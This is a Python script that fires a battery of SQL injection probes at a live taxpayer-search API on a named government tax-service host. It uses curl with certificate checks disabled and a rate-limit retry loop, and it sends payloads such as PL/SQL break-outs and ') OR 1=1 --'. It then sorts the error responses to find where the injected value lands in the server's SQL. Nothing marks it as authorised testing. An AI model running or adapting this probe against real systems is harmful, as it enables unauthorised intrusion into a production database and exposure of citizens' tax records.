"""Decisive battery for the `operation` slot of SearchDataAction.

Target: POST /api/grp-public/grp/dispatch/SearchDataAction  (ms-grp-public -> ms-grp-rest:9106)
The `operation` field is spliced raw into the SQL executed by ms-grp-rest.  This battery
answers one question: in which SQL context does the value land?

  T1  op='' (two quotes)   -> 200 means the slot is a QUOTED string argument
                              (call text like {call P(?,?,'''')}), 500 means raw splice
  T2  op='NULL'            -> same discriminator
  T4  PL/SQL break-out     -> op="'); NULL; END; --" => a changed error means the Oracle
                              JDBC escape {call ...} is sent to the server as BEGIN ... END;
  T5  op=')'  op=','       -> argument-position probes
  T6  op='= 1'             -> numeric operator slot
  T10 op=') OR 1=1 --'     -> closing the argument list

Usage: python3 tools/grp/probe_slot.py [--slow]
"""
import json
import subprocess
import sys
import time

URL = "https://grp.nalog.gov.by/api/grp-public/grp/dispatch/SearchDataAction"
GAP = 1.2 if "--slow" not in sys.argv else 2.0


def query(op, name="Владимир", unp="100235551", tries=6):
    body = {k: v for k, v in {"unp": unp, "name": name, "operation": op}.items() if v != ""}
    raw_body = json.dumps(body, ensure_ascii=False)
    for _ in range(tries):
        p = subprocess.run(
            ["curl", "-sSk", "-m", "40", "-X", "POST", "-H", "Content-Type: application/json",
             "-d", raw_body, URL],
            capture_output=True,
        )
        raw = p.stdout
        if raw.startswith(b"Too many") or raw.startswith(b"HTTP/"):
            time.sleep(2.5)
            continue
        try:
            d = json.loads(raw)
        except Exception:
            return f"NON-JSON len={len(raw)} {raw[:120]!r}"
        status = d.get("status")
        if status == 500:
            msg = str(d.get("message", ""))
            kind = "BadSqlGrammar" if "bad SQL grammar" in msg else msg[:70]
            return f"500 [{kind}] len={len(raw)}"
        if status == 400:
            return f"400 [{str(d.get('message'))[:60]}]"
        if "payerSeeks" in d:
            rows = d.get("payerSeeks") or []
            first = rows[0].get("vunp") if rows else None
            return f"200 rows={len(rows)} first_vunp={first}"
        return f"200 {json.dumps(d, ensure_ascii=False)[:100]}"
    return "429 (rate limited)"


CASES = [
    ("BASELINE op='='", "=", "Владимир", "100235551"),
    ("T1 op='' (2 quotes)", "''", "Владимир", "100235551"),
    ("T2 op=NULL", "NULL", "Владимир", "100235551"),
    ("T3 op=x''x", "x''x", "Владимир", "100235551"),
    ("T4 op=PLSQL break", "'); NULL; END; --", "Владимир", "100235551"),
    ("T4b op=PLSQL break2", "'); NULL; --", "Владимир", "100235551"),
    ("T5 op=paren", ")", "Владимир", "100235551"),
    ("T5b op=comma", ",", "Владимир", "100235551"),
    ("T6 op='= 1'", "= 1", "Владимир", "100235551"),
    ("T7 op=quote only", "'", "Владимир", "100235551"),
    ("T8 op=doublequote", '"', "Владимир", "100235551"),
    ("T9 op=1", "1", "Владимир", "100235551"),
    ("T10 op=') OR 1=1 --'", ") OR 1=1 --", "Владимир", "100235551"),
    ("T11 op=LIKE", "LIKE", "Владимир", "100235551"),
    ("T12 op='>'", ">", "Владимир", "100235551"),
    ("T13 op='<>'", "<>", "Владимир", "100235551"),
]

for label, op, name, unp in CASES:
    print(f"{label:26} -> {query(op, name, unp)}", flush=True)
    time.sleep(GAP)
